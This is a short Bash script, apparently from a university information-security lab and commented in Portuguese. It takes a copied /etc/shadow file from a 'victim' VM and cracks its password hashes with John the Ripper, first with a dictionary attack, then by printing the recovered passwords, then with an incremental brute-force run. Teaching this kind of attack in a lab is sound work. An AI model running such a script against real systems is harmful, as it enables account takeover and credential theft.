#!/bin/bash
# =============================================================================
# SCRIPT DE ATAQUE - Quebra de Hash com John the Ripper
# Disciplina: Segurança da Informação
# Pré-requisito: Ter obtido o arquivo /etc/shadow da VM vítima
#                (via acesso físico à VM ou dump em ambiente de lab)
# =============================================================================

SHADOW_FILE="./hashes/shadow.txt"
WORDLIST="./wordlists/passwords.txt"
OUTPUT_LOG="./logs/john_result.txt"

echo "=============================================="
echo " FASE 1C — QUEBRA DE HASH com John the Ripper"
echo "=============================================="

# -------------------------------------------------
# ETAPA 1: Extrair apenas as linhas com hash do shadow
# -------------------------------------------------
echo "[*] Verificando arquivo de hashes: $SHADOW_FILE"
if [ ! -f "$SHADOW_FILE" ]; then
  echo "[!] Arquivo $SHADOW_FILE não encontrado."
  echo "    Em lab: copie o /etc/shadow da VM vítima para este caminho."
  exit 1
fi

# -------------------------------------------------
# ETAPA 2: Ataque de dicionário
# -------------------------------------------------
echo "[+] Iniciando ataque de dicionário..."
john --wordlist="$WORDLIST" "$SHADOW_FILE" | tee "$OUTPUT_LOG"

echo ""
echo "[+] Senhas descobertas:"
john --show "$SHADOW_FILE" | tee -a "$OUTPUT_LOG"

echo ""
echo "[*] Resultado salvo em: $OUTPUT_LOG"

# -------------------------------------------------
# ETAPA 3 (opcional): Ataque de força bruta pura
# -------------------------------------------------
echo ""
echo "[+] Ataque incremental (brute force puro) — pressione Ctrl+C para parar:"
john --incremental=Digits "$SHADOW_FILE" | tee -a "$OUTPUT_LOG"
